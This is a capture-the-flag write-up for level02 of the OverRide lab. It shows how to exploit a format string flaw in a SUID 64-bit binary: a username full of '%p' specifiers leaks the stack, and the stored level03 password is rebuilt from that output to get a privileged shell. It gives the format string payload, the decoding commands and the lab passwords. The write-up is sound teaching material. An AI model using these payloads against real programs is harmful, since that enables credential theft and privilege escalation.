# Project Global instructions
## log with SSH on localhost or IP shown on network (routed to 4242 in QEMU)
```bash
ssh level02@127.0.0.1 -p 42420
```

> Once logged-in, you will have to find a way to read the ".pass" file with the "level0X" user account of the next level (X = number of next level).  
This ".pass" file is located at the home root of each (level00 exclu) user.

***********************************

## LOGIN
Login: level02  
password : PwBLgNa8p8MTKW57S7zxVAQCxnCpV8JqTTs9XEBv

## Check the home directory and permissions
```bash
level02@OverRide:~$ ls -l
total 12
-rwsr-s---+ 1 level03 users 9452 Sep 10  2016 level02
```

We have an executable file level02 with the SUID bit set, owned by level03.

## Try to run the executable
```bash
level02@OverRide:~$ ./level02
===== [ Secure Access System v1.0 ] =====
/***************************************\
| You must login to access this system. |
\**************************************/
--[ Username: test_user
--[ Password: test_password
*****************************************
test_user does not have access!
```

The program asks for a username and a password. If the credentials are incorrect, it displays a failure message.

## Check the file type
```bash
level02@OverRide:~$ file level02
level02: setuid setgid ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked (uses shared libs), for GNU/Linux 2.6.24, BuildID[sha1]=0xf639d5c443e6ff1c50a0f8393461c0befc329e71, not stripped
```

It's a 64-bit ELF executable.

## Decompile the executable with Ghidra software or online Decompiler Explorer (https://dogbolt.org)
Open the executable in Ghidra; we need to import the executable locally.

```bash
scp -P 42420 level02@127.0.0.1:level02 .
level02 100% 9452   479.1KB/s   00:00
```

- Analyze the file in Ghidra (or review the provided source.c).  
- Check the decompiled code (or provided source).

## Key findings from the C code
Refer to level02/source.c for full code:

```bash
// Simplified relevant parts:
char ptr[48]; // Buffer where the flag for level03 is stored
char s2[96];  // Buffer for username input
char s[96];   // Buffer for password input

int main(void) {
    // ...
    FILE *stream = fopen("/home/users/level03/.pass", "r");
    fread(ptr, 1, 0x29, stream); // Reads 41 bytes (the flag) into ptr
    fclose(stream);
    // ...
    printf("--[ Username: ");
    fgets(s2, 100, stdin); // Reads username into s2
    // ... (removes newline from s2)
    printf("--[ Password: ");
    fgets(s, 100, stdin);  // Reads password into s
    // ... (removes newline from s)

    if (strncmp(ptr, s, 0x29uLL)) { // Compares input password (s) with the flag (ptr)
        printf(s2); // VULNERABILITY: Username (s2) is used as format string if password is wrong
        puts(" does not have access!");
        exit(1);
    } else {
        // Success branch: password matches flag
        printf("Greetings, %s!\n", s2);
        system("/bin/sh");
    }
    return 0;
}
```

- The program reads the content of the file /home/users/level03/.pass into a local variable ptr.  
- It then compares the password entered by the user (s) with the content of ptr.  
- If the password is incorrect, it uses the entered username (s2) as the format string for printf.  
- This is a Format String Vulnerability.  

## Exploit Plan: Format String Vulnerability to Leak Data from Stack
Since ptr (containing the flag) is a local variable on the stack, its content can be leaked by using format specifiers like %p (or %x) in the username (s2).  
We will provide a username containing multiple %p s and an incorrect password to trigger the vulnerable printf(s2)

## 1. Leak Stack Contents
```bash
level02@OverRide:~$ ./level02
===== [ Secure Access System v1.0 ] =====
/***************************************\
| You must login to access this system. |
\**************************************/
--[ Username: AAAA%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p
--[ Password: wrongpassword
*****************************************
AAAA0x7fffffffe4c0(nil)0x770x2a2a2a2a2a2a2a2a0x2a2a2a2a2a2a2a2a0x7fffffffe6b80x1f7ff9a080x736170676e6f72770x64726f7773(nil)(nil)(nil)(nil)(nil)(nil)(nil)(nil)(nil)(nil)0x100000000(nil)0x756e5052343768480x45414a35617339510x377a7143574e67580x354a35686e4758730x48336750664b394d(nil)0x70257025414141410x70257025702570250x70257025702570250x70257025702570250x7025702570257025 does not have access!
level02@OverRide:~$ echo 0x736170676e6f7277 | xxd -r -p | rev
wrongpas
level02@OverRide:~$ echo 0x64726f7773 | xxd -r -p | rev
sword
```

* The value 0x736170676e6f7277 corresponds to "wrongpas" and 0x64726f7773 corresponds to "sword" from "wrongpassword"

## 2. Identify and Reconstruct the Flag
In the output above, the following values correspond to the flag stored in ptr on the stack (in Little Endian, each value represents 8 bytes):

0x756e505234376848  
0x45414a3561733951  
0x377a7143574e6758  
0x354a35686e475873  
0x48336750664b394d

Reconstructing the flag (each 8-byte block is reversed):  
0x756e505234376848 -> 48 68 37 34 52 50 6e 75 -> Hh74RPnu  
0x45414a3561733951 -> 51 39 73 61 35 4a 41 45 -> Q9sa5JAE  
0x377a7143574e6758 -> 58 67 4e 57 43 71 7a 37 -> XgNWCqz7  
0x354a35686e475873 -> 73 58 47 6e 68 35 4a 35 -> sXGnh5J5  
0x48336750664b394d -> 4d 39 4b 66 50 67 33 48 -> M9KfPg3H

```bash
level02@OverRide:~$ echo 0x756e505234376848 | xxd -r -p | rev
Hh74RPnu
level02@OverRide:~$ echo 0x45414a3561733951 | xxd -r -p | rev
Q9sa5JAE
level02@OverRide:~$ echo 0x377a7143574e6758 | xxd -r -p | rev
XgNWCqz7
level02@OverRide:~$ echo 0x354a35686e475873 | xxd -r -p | rev
sXGnh5J5
level02@OverRide:~$ echo 0x48336750664b394d | xxd -r -p | rev
M9KfPg3H
```

> Full flag: Hh74RPnuQ9sa5JAEXgNWCqz7sXGnh5J5M9KfPg3H

## 3. Use the Leaked Flag
```bash
level02@OverRide:~$ ./level02
===== [ Secure Access System v1.0 ] =====
/***************************************\
| You must login to access this system. |
\**************************************/
--[ Username: any_name_works
--[ Password: Hh74RPnuQ9sa5JAEXgNWCqz7sXGnh5J5M9KfPg3H
*****************************************
Greetings, any_name_works!
$
```

> We are authenticated and have a shell with level03 privileges.

## Get the flag
```bash
$ whoami
level03
$ cd ../level03
$ pwd
/home/users/level03
$ cat .pass
Hh74RPnuQ9sa5JAEXgNWCqz7sXGnh5J5M9KfPg3H
```

## Access level03
```bash
level02@OverRide:~$ su level03
Password: Hh74RPnuQ9sa5JAEXgNWCqz7sXGnh5J5M9KfPg3H
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      FILE
Partial RELRO   Canary found      NX enabled    No PIE          No RPATH   No RUNPATH   /home/users/level03/level03
level03@OverRide:~$
```
